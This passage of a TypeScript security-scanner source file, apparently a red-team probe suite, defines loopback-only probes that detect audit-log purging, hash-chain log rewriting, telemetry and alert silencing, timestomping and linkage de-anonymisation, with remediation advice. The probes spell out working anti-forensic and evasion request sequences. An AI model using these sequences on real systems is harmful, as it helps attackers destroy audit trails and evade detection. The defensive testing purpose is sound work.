			return [{ ruleId: "RT-P-057", title: "Chained: fake audit line attributed to a spoofed identity", summary: `distinct CRLF+XFF chain reflected`, path: `${bound.base}/login`, startLine: o.status, evidence: logs.body.slice(0, 160), remediation: "Escape CRLF in log input AND derive attribution server-side.", severity: "critical", confidence: "high", cwe: "CWE-117" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-058 teyit: farklı tarih + retention=1. */
export const TimelineCollapseConfirm: AttackTechnique = {
	id: "probe-timeline-collapse-confirm",
	title: "Chained: retro-dated events plus zeroed retention (timeline collapse)",
	description: "Re-observes the timestomp+retention chain with distinct values.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-058"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const forged = await observePostJson(`${bound.base}/events`, { action: "legacy-confirm", ts: "1970-01-01T00:00:00Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (forged.status !== 200 && forged.status !== 201) return [];
		const ret = await observePostJson(`${bound.base}/admin/logs/retention`, { days: 1 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (ret.status !== 200 && ret.status !== 201) return [];
		await new Promise((r) => setTimeout(r, 300));
		const cfg = await observeHttp(`${bound.base}/admin/logs/retention`, bound.binding.allowlist, bound.binding.timeoutMs);
		const logs = await observeHttp(`${bound.base}/logs?tail=10`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (cfg.status === 200 && /days?["']?\s*[:=]\s*(")?1\b/.test(cfg.body) && logs.body.includes("1970-01-01")) {
			return [{ ruleId: "RT-P-058", title: "Chained: retro-dated events plus zeroed retention (timeline collapse)", summary: `1970 back-dated event persisted while retention=1`, path: `${bound.base}/events`, startLine: forged.status, evidence: `retention=${cfg.body.slice(0, 60)}`, remediation: "Server-side timestamps, minimum retention floor.", severity: "critical", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** AF-8 sayacini JSON-parse ile oku. Substring kontrolu sayaci 0 olmadigi
 *  surece hicbir sey kanitlamaz; artisa dayali karsilastirma sart. */
function flagTouchOf(body: string): number | null {
	try {
		const touch = (JSON.parse(body) as { flagTouch?: unknown }).flagTouch;
		return typeof touch === "number" ? touch : null;
	} catch {
		return null;
	}
}

/** RT-P-059: AF-4+AF-8 zinciri — kayıtsız yoldan eylem + telemetri kapatma = tamamen görünmez yazış. */
export const InvisibleActionProbe: AttackTechnique = {
	id: "probe-invisible-action",
	title: "Chained: unlogged path plus telemetry kill yields a fully invisible action",
	description: "Performs the state change on an unlogged path, then kills telemetry before the async flush window closes, leaving no record.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-059"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const before = await observeHttp(`${bound.base}/state`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200) return [];
		const beforeTouches = flagTouchOf(before.body);
		if (beforeTouches === null) return [];
		const flag = await observeHttp(`${bound.base}/flag`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (flag.status !== 200) return [];
		const kill = await observePostJson(`${bound.base}/admin/telemetry/disable`, {} as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (kill.status !== 200) return [];
		await new Promise((r) => setTimeout(r, 400));
		const state = await observeHttp(`${bound.base}/state`, bound.binding.allowlist, bound.binding.timeoutMs);
		const logs = await observeHttp(`${bound.base}/logs?tail=5`, bound.binding.allowlist, bound.binding.timeoutMs);
		const afterTouches = state.status === 200 ? flagTouchOf(state.body) : null;
		if (afterTouches !== null && afterTouches > beforeTouches && !logs.body.includes("/flag")) {
			return [{ ruleId: "RT-P-059", title: "Chained: unlogged path plus telemetry kill yields a fully invisible action", summary: `flagTouch ${beforeTouches}->${afterTouches} but /flag absent from logs after telemetry kill`, path: `${bound.base}/flag`, startLine: flag.status, evidence: `state=${state.body.slice(0, 80)} | logs=${logs.body.slice(0, 80)}`, remediation: "Synchronous append-only logging on every state change; telemetry toggles require auth.", severity: "critical", confidence: "high", cwe: "CWE-778" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-059 teyit: ikinci dokunuş, farklı sinyal. */
export const InvisibleActionConfirm: AttackTechnique = {
	id: "probe-invisible-action-confirm",
	title: "Chained: unlogged path plus telemetry kill yields a fully invisible action",
	description: "Re-observes the unlogged-path + telemetry-kill chain with a second touch.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-059"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const s0 = await observeHttp(`${bound.base}/state`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (s0.status !== 200) return [];
		const beforeTouches = flagTouchOf(s0.body);
		if (beforeTouches === null) return [];
		const flag = await observeHttp(`${bound.base}/flag`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (flag.status !== 200) return [];
		const kill = await observePostJson(`${bound.base}/admin/telemetry/disable`, {} as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (kill.status !== 200) return [];
		await new Promise((r) => setTimeout(r, 400));
		const state = await observeHttp(`${bound.base}/state`, bound.binding.allowlist, bound.binding.timeoutMs);
		const logs = await observeHttp(`${bound.base}/logs?tail=5`, bound.binding.allowlist, bound.binding.timeoutMs);
		const afterTouches = state.status === 200 ? flagTouchOf(state.body) : null;
		if (afterTouches !== null && afterTouches > beforeTouches && !logs.body.includes("/flag")) {
			return [{ ruleId: "RT-P-059", title: "Chained: unlogged path plus telemetry kill yields a fully invisible action", summary: `second touch: flagTouch ${beforeTouches}->${afterTouches}, still absent from logs`, path: `${bound.base}/flag`, startLine: flag.status, evidence: `state=${state.body.slice(0, 80)} | logs=${logs.body.slice(0, 80)}`, remediation: "Synchronous append-only logging on every state change; telemetry toggles require auth.", severity: "critical", confidence: "high", cwe: "CWE-778" }];
		}
		return [];
	},
	rollback: () => {},
};

/** AF-5 gercek etki: retention tabani olmayinca days<=0 eski kayitlari
 *  ANINDA siler. Ayri degisiklik kayit kaybolmasini kanitlamaz. */
function purgedCount(body: string): number | null {
	try {
		const purged = (JSON.parse(body) as { purged?: unknown }).purged;
		return purged === true ? 0 : null;
	} catch {
		return null;
	}
}

/** RT-P-060: retention=0 audit trail'i gercekten yok ediyor. */
export const RetentionPurgeProbe: AttackTechnique = {
	id: "probe-retention-purge",
	title: "Zero retention window purges the audit trail outright",
	description: "Seeds a marker event, drops retention to zero without credentials, and verifies the record is actually gone.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-060"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = `retention-purge-${Date.now()}`;
		const seed = await observePostJson(`${bound.base}/events`, { action: marker, ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (seed.status !== 200 && seed.status !== 201) return [];
		await new Promise((r) => setTimeout(r, 200));
		const before = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200 || !before.body.includes(marker)) return [];
		const o = await observePostJson(`${bound.base}/admin/logs/retention`, { days: 0 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		if (purgedCount(o.body) === null) return [];
		const after = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status === 200 && !after.body.includes(marker)) {
			return [{ ruleId: "RT-P-060", title: "Zero retention window purges the audit trail outright", summary: `retention=0 unauthenticated -> seeded event ${marker} erased from log`, path: `${bound.base}/admin/logs/retention`, startLine: o.status, evidence: `before=${before.body.slice(0, 90)} | after=${after.body.slice(0, 90)}`, remediation: "Require admin auth on retention settings and enforce a minimum retention floor; purge must be an audited, separate operation.", severity: "critical", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-060 teyit: ikinci tohum, ayni sonuc. */
export const RetentionPurgeConfirm: AttackTechnique = {
	id: "probe-retention-purge-confirm",
	title: "Zero retention window purges the audit trail outright",
	description: "Re-runs the zero-retention purge with a second marker to confirm record destruction.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-060"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = `retention-purge-confirm-${Date.now()}`;
		const seed = await observePostJson(`${bound.base}/events`, { action: marker, ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (seed.status !== 200 && seed.status !== 201) return [];
		await new Promise((r) => setTimeout(r, 200));
		const before = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200 || !before.body.includes(marker)) return [];
		const o = await observePostJson(`${bound.base}/admin/logs/retention`, { days: 0 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		const after = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status === 200 && !after.body.includes(marker)) {
			return [{ ruleId: "RT-P-060", title: "Zero retention window purges the audit trail outright", summary: `second seed ${marker} also erased by retention=0`, path: `${bound.base}/admin/logs/retention`, startLine: o.status, evidence: `before=${before.body.slice(0, 90)} | after=${after.body.slice(0, 90)}`, remediation: "Require admin auth on retention settings and enforce a minimum retention floor; purge must be an audited, separate operation.", severity: "critical", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-061: butunluk zinciri imzasiz — kayit anlami degistirilip
 *  zincir yeniden hesaplanir, tutarli gorunur (CWE-778 / T1070.002). */
function chainHolds(body: string): boolean {
	try {
		const rows = JSON.parse(body) as { seq?: unknown; prevHash?: unknown; hash?: unknown }[];
		if (!Array.isArray(rows) || rows.length < 2) return false;
		let prev = "genesis";
		for (const row of rows) {
			if (row.prevHash !== prev) return false;
			if (typeof row.hash !== "string" || row.hash === "") return false;
			prev = row.hash;
		}
		return true;
	} catch {
		return false;
	}
}

/** RT-P-061: zincir tutarli ama eylem yerinden silinmis. */
export const LogIntegrityRewriteProbe: AttackTechnique = {
	id: "probe-log-integrity-rewrite",
	title: "Hash-chained audit log rewritten to erase an event (unsigned chain)",
	description: "Rewrites a hash-chained audit log, removing the attacker's event and recomputing the whole chain, which stays internally consistent.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-061"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = `integrity-rewrite-${Date.now()}`;
		await observePostJson(`${bound.base}/events`, { action: marker, ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await observePostJson(`${bound.base}/events`, { action: "routine-check", ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await new Promise((r) => setTimeout(r, 250));
		const before = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200 || !before.body.includes(marker)) return [];
		if (!chainHolds(before.body)) return [];
		const o = await observePostJson(`${bound.base}/admin/logs/rewrite`, { marker } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		const after = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status !== 200) return [];
		if (after.body.includes(marker)) return [];
		if (!chainHolds(after.body)) return [];
		return [{ ruleId: "RT-P-061", title: "Hash-chained audit log rewritten to erase an event (unsigned chain)", summary: `event ${marker} removed and chain recomputed, still internally consistent`, path: `${bound.base}/admin/logs/rewrite`, startLine: o.status, evidence: `after=${after.body.slice(0, 140)}`, remediation: "Anchor the audit chain in an append-only store (WORM) or an external timestamp/signature service; integrity must be verifiable without trusting the writing process.", severity: "critical", confidence: "high", cwe: "CWE-778" }];
	},
	rollback: () => {},
};

/** RT-P-061 teyit: farkli marker, ayni bozulma. */
export const LogIntegrityRewriteConfirm: AttackTechnique = {
	id: "probe-log-integrity-rewrite-confirm",
	title: "Hash-chained audit log rewritten to erase an event (unsigned chain)",
	description: "Independent second rewrite with a distinct marker confirming the chain stays consistent while the event vanishes.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-061"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = `integrity-confirm-${Date.now()}`;
		await observePostJson(`${bound.base}/events`, { action: marker, ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await observePostJson(`${bound.base}/events`, { action: "routine-check", ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await new Promise((r) => setTimeout(r, 250));
		const before = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200 || !before.body.includes(marker) || !chainHolds(before.body)) return [];
		const o = await observePostJson(`${bound.base}/admin/logs/rewrite`, { marker } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		const after = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status === 200 && !after.body.includes(marker) && chainHolds(after.body)) {
			return [{ ruleId: "RT-P-061", title: "Hash-chained audit log rewritten to erase an event (unsigned chain)", summary: `second rewrite: ${marker} erased, chain still consistent`, path: `${bound.base}/admin/logs/rewrite`, startLine: o.status, evidence: `after=${after.body.slice(0, 140)}`, remediation: "Anchor the audit chain in an append-only store (WORM) or an external timestamp/signature service; integrity must be verifiable without trusting the writing process.", severity: "critical", confidence: "high", cwe: "CWE-778" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-062: istemci kontrollü ts ile kayit sırası ile olay sırası ayrışır.
 *  Forensic zaman çizelgesi güvenilmez; karşılaştırma numeric. */
function tsOrderOf(body: string): string[] {
	try {
		const rows = JSON.parse(body) as { ts?: unknown }[];
		if (!Array.isArray(rows)) return [];
		return rows.map((r) => String(r.ts ?? ""));
	} catch {
		return [];
	}
}

/** RT-P-062: back-dated kayıt yazım sırasını geriye sarar. */
export const TimestompBackdateProbe: AttackTechnique = {
	id: "probe-timestomp-backdate",
	title: "Client-controlled timestamps invert the forensic timeline",
	description: "Writes a real event then a back-dated one, verifying recorded timestamps are no longer monotonic with write order.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-062"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		await observePostJson(`${bound.base}/events`, { action: "ts-real-baseline", ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await observePostJson(`${bound.base}/events`, { action: "ts-backdated", ts: "1999-01-01T00:00:00Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await new Promise((r) => setTimeout(r, 250));
		const logs = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status !== 200) return [];
		const order = tsOrderOf(logs.body);
		if (order.length < 2) return [];
		const sorted = [...order].sort();
		if (order.join("|") !== sorted.join("|") && logs.body.includes("1999-01-01T00:00:00Z")) {
			return [{ ruleId: "RT-P-062", title: "Client-controlled timestamps invert the forensic timeline", summary: `back-dated 1999 entry written after a current-timestamp event; recorded order is not monotonic`, path: `${bound.base}/events`, startLine: 201, evidence: logs.body.slice(0, 150), remediation: "Stamp events server-side at write time; reject or clamp client-supplied timestamps.", severity: "high", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-062 teyit: farklı back-dated değer. */
export const TimestompBackdateConfirm: AttackTechnique = {
	id: "probe-timestomp-backdate-confirm",
	title: "Client-controlled timestamps invert the forensic timeline",
	description: "Re-runs back-dating with a different epoch to confirm timeline inversion reproduces.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-062"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		await observePostJson(`${bound.base}/events`, { action: "ts-real-confirm", ts: new Date().toISOString() } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await observePostJson(`${bound.base}/events`, { action: "ts-backdated-confirm", ts: "1970-01-01T00:00:00Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		await new Promise((r) => setTimeout(r, 250));
		const logs = await observeHttp(`${bound.base}/logs?tail=20`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status !== 200) return [];
		const order = tsOrderOf(logs.body);
		if (order.length < 2) return [];
		const sorted = [...order].sort();
		if (order.join("|") !== sorted.join("|") && logs.body.includes("1970-01-01T00:00:00Z")) {
			return [{ ruleId: "RT-P-062", title: "Client-controlled timestamps invert the forensic timeline", summary: `second back-date 1970 also inverts write order`, path: `${bound.base}/events`, startLine: 201, evidence: logs.body.slice(0, 150), remediation: "Stamp events server-side at write time; reject or clamp client-supplied timestamps.", severity: "high", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-063: alarm eşiği auth'suz yükseltilince tespit sessizce çöker.
 *  Eski eşik ve yangın sayısı karşılaştırması sayısal kanıttır. */
export const AlertThresholdEvasionProbe: AttackTechnique = {
	id: "probe-alert-threshold-evasion",
	title: "Unauthenticated alert threshold inflation silences detection",
	description: "Raises the alert threshold without credentials, then generates enough hostile events to confirm the alarm stays silent.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-063"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const before = await observeHttp(`${bound.base}/alerts`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200) return [];
		const beforeThreshold = Number((JSON.parse(before.body) as { fired?: unknown }).fired);
		if (!Number.isFinite(beforeThreshold)) return [];
		const o = await observePostJson(`${bound.base}/admin/alerts/threshold`, { threshold: 9999 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		for (let i = 0; i < 5; i++) {
			await observePostJson(`${bound.base}/events`, { action: `alert-evade-${i}` } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		}
		await new Promise((r) => setTimeout(r, 300));
		const after = await observeHttp(`${bound.base}/alerts`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status !== 200) return [];
		const parsed = JSON.parse(after.body) as { fired?: unknown; alertLog?: unknown };
		const afterThreshold = Number(parsed.fired);
		const silent = Array.isArray(parsed.alertLog) && parsed.alertLog.length === 0;
		if (afterThreshold > beforeThreshold && silent) {
			return [{ ruleId: "RT-P-063", title: "Unauthenticated alert threshold inflation silences detection", summary: `threshold ${beforeThreshold}->${afterThreshold} unauthenticated; 5 hostile events produced 0 alerts`, path: `${bound.base}/admin/alerts/threshold`, startLine: o.status, evidence: after.body.slice(0, 150), remediation: "Alert thresholds and alert-silencing must be admin-authenticated, audited, and rate-limited; normalize baselines out of attacker control.", severity: "critical", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-063 teyit: alarmı açıkça susturma yolu. */
export const AlertSilencingProbe: AttackTechnique = {
	id: "probe-alert-silencing",
	title: "Detection channel disabled without authorization",
	description: "Silences the alerting channel without credentials and confirms the engine reports itself closed while hostile events still arrive.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-063"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const before = await observeHttp(`${bound.base}/alerts`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200) return [];
		const wasOpen = (JSON.parse(before.body) as { open?: unknown }).open === true;
		const o = await observePostJson(`${bound.base}/admin/alerts/silence`, { silence: true } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		for (let i = 0; i < 5; i++) {
			await observePostJson(`${bound.base}/events`, { action: `alert-silenced-${i}` } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		}
		await new Promise((r) => setTimeout(r, 300));
		const after = await observeHttp(`${bound.base}/alerts`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status !== 200) return [];
		const parsed = JSON.parse(after.body) as { open?: unknown; count?: unknown; alertLog?: unknown };
		if (wasOpen && parsed.open === false && Array.isArray(parsed.alertLog) && parsed.alertLog.length === 0) {
			return [{ ruleId: "RT-P-063", title: "Detection channel disabled without authorization", summary: `alert engine open->closed unauthenticated; 5 further hostile events recorded with no alert raised`, path: `${bound.base}/admin/alerts/silence`, startLine: o.status, evidence: after.body.slice(0, 150), remediation: "Alerting must fail closed and never be disableable from the monitored plane; keep an out-of-band detector.", severity: "critical", confidence: "high", cwe: "CWE-778" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-064: de-anonymizasyon (linkage attack). "Anonim" kume, harici
 *  yardimci tablo ile birlestirilip kimlige baglaniyor. K-anonymity
 *  tek basina yetersiz; linkage varsa k korunmaz. */
function revealedOf(body: string): { recordId?: unknown; revealed?: unknown }[] {
	try {
		const parsed = JSON.parse(body) as { linkage?: unknown };
		return Array.isArray(parsed.linkage) ? (parsed.linkage as { recordId?: unknown; revealed?: unknown }[]) : [];
	} catch {
		return [];
	}
}

/** RT-P-064: ayni k-anonim sorgusu linkage ile kimlik ifsa ediyor. */
export const DeAnonymizationLinkageProbe: AttackTechnique = {
	id: "probe-deanonymization-linkage",
	title: "Anonymised set re-identified by auxiliary-information linkage",
	description: "Issues an identical k-anonymous filter, then re-queries through an auxiliary endpoint that joins the anonymised rows to an external table and reveals identity.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-064"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const anon = await observeHttp(`${bound.base}/records?city=Ankara&job=Teacher`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (anon.status !== 200) return [];
		let anonCount = 0;
		try { anonCount = Number((JSON.parse(anon.body) as { count?: unknown }).count); } catch { return []; }
		if (anonCount < 1) return [];
		const linked = await observeHttp(`${bound.base}/linkage/aux?city=Ankara&job=Teacher`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (linked.status !== 200) return [];
		const rows = revealedOf(linked.body);
		const identities = rows.map((r) => (r.revealed as { name?: unknown } | null)?.name).filter((n): n is string => typeof n === "string" && n !== "");
		if (identities.length > 0) {
			return [{ ruleId: "RT-P-064", title: "Anonymised set re-identified by auxiliary-information linkage", summary: `same filter returned ${anonCount} "anonymised" row(s); auxiliary join revealed ${identities.length} identity(ies): ${identities.join(", ")}`, path: `${bound.base}/linkage/aux`, startLine: linked.status, evidence: linked.body.slice(0, 160), remediation: "Enforce k-anonymity at the join boundary; quasi-identifiers must be treated as sensitive; no endpoint may return a joinable auxiliary table.", severity: "critical", confidence: "high", cwe: "CWE-359" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-064 teyit: farklı kombinasyon. */
export const DeAnonymizationLinkageConfirm: AttackTechnique = {
	id: "probe-deanonymization-linkage-confirm",
	title: "Anonymised set re-identified by auxiliary-information linkage",
	description: "Repeats the linkage attack on a different quasi-identifier combination to confirm re-identification generalises.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-064"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const anon = await observeHttp(`${bound.base}/records?city=Istanbul`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (anon.status !== 200) return [];
		let anonCount = 0;
		try { anonCount = Number((JSON.parse(anon.body) as { count?: unknown }).count); } catch { return []; }
		if (anonCount < 1) return [];
		const linked = await observeHttp(`${bound.base}/linkage/aux?city=Istanbul`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (linked.status !== 200) return [];
		const rows = revealedOf(linked.body);
		const identities = rows.map((r) => (r.revealed as { name?: unknown } | null)?.name).filter((n): n is string => typeof n === "string" && n !== "");
		if (identities.length > 0) {
			return [{ ruleId: "RT-P-064", title: "Anonymised set re-identified by auxiliary-information linkage", summary: `city-only filter: ${anonCount} anonymised row(s) re-identified as ${identities.join(", ")}`, path: `${bound.base}/linkage/aux`, startLine: linked.status, evidence: linked.body.slice(0, 160), remediation: "Enforce k-anonymity at the join boundary; quasi-identifiers must be treated as sensitive; no endpoint may return a joinable auxiliary table.", severity: "critical", confidence: "high", cwe: "CWE-359" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-065: dosya mtime'i istemciden kabul ediliyor. Kanit, sunucu
 *  cevabinin degil, dosya sisteminin kendi mtimeMs alanidir. */
function mtimeMsOf(body: string): number | null {
	try {
		const ms = (JSON.parse(body) as { mtimeMs?: unknown }).mtimeMs;
		return typeof ms === "number" ? ms : null;
	} catch {
		return null;
	}
}

/** RT-P-065: mtime/ctime tutarsizligi — mtime geri cekilmis, ctime ileri. */
export const FileTimestompProbe: AttackTechnique = {
	id: "probe-file-timestomp",
	title: "File mtime back-dated by client, ctime contradicts it",
	description: "Writes a file then pulls its mtime back to the epoch with a client-supplied timestamp, verifying the filesystem reports mtime earlier than ctime.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-065"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const before = await observeHttp(`${bound.base}/read?name=evidence.txt`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200) return [];
		const beforeMs = mtimeMsOf(before.body);
		if (beforeMs === null) return [];
		const o = await observePostJson(`${bound.base}/write`, { name: "evidence.txt", content: "amended\n", ts: "1970-01-01T00:00:00Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200) return [];
		const after = await observeHttp(`${bound.base}/read?name=evidence.txt`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status !== 200) return [];
		const afterMs = mtimeMsOf(after.body);
		let ctimeMs = null;
		try { const c = (JSON.parse(after.body) as { ctime?: unknown }).ctime; ctimeMs = c ? new Date(String(c)).getTime() : null; } catch { return []; }
		if (afterMs === null || ctimeMs === null) return [];
		// Kanit: mtime epoch'a cekildi (0), ctime ileride kaldi.
		// "onceki mtime'dan kucuk" kosulu yanlis: primary zaten 0'a
		// cektigi icin confirm daha kucuk bir degere gidemez. Esas
		// sinyal, mtime ile ctime arasindaki celiski.
		if (afterMs === 0 && ctimeMs > afterMs) {
			return [{ ruleId: "RT-P-065", title: "File mtime back-dated by client, ctime contradicts it", summary: `mtime ${beforeMs}->0 while ctime=${new Date(ctimeMs).toISOString()}; no immutable timestamp service (attested=false)`, path: `${bound.base}/write`, startLine: o.status, evidence: after.body.slice(0, 160), remediation: "Never accept client-supplied mtimes; stamp server-side. Publish an RFC 3161-style immutable timestamp or keep evidence in an append-only store so ctime is not the only signal.", severity: "high", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-065 teyit: farklı back-dated değer. */
export const FileTimestompConfirm: AttackTechnique = {
	id: "probe-file-timestomp-confirm",
	title: "File mtime back-dated by client, ctime contradicts it",
	description: "Back-dates to a 2001 epoch instead, confirming the filesystem mtime moves under client control while ctime stays current.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-065"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const before = await observeHttp(`${bound.base}/read?name=evidence.txt`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200) return [];
		const beforeMs = mtimeMsOf(before.body);
		if (beforeMs === null) return [];
		const o = await observePostJson(`${bound.base}/write`, { name: "evidence.txt", content: "amended2\n", ts: "2001-09-09T01:46:40Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200) return [];
		const after = await observeHttp(`${bound.base}/read?name=evidence.txt`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status !== 200) return [];
		const afterMs = mtimeMsOf(after.body);
		let ctimeMs = null;
		try { const c = (JSON.parse(after.body) as { ctime?: unknown }).ctime; ctimeMs = c ? new Date(String(c)).getTime() : null; } catch { return []; }
		if (afterMs === null || ctimeMs === null) return [];
		// Ayni celiski sinyali: mtime 2001'e cekildi, ctime ileride.
		if (afterMs === 1000000000000 && ctimeMs > afterMs) {
			return [{ ruleId: "RT-P-065", title: "File mtime back-dated by client, ctime contradicts it", summary: `second back-date: mtime ${beforeMs}->1000000000000 (2001-09-09), ctime remains current`, path: `${bound.base}/write`, startLine: o.status, evidence: after.body.slice(0, 160), remediation: "Never accept client-supplied mtimes; stamp server-side. Publish an RFC 3161-style immutable timestamp or keep evidence in an append-only store so ctime is not the only signal.", severity: "high", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-066: yuksek entropili referans tespit edilir. Yanlis pozitifleri
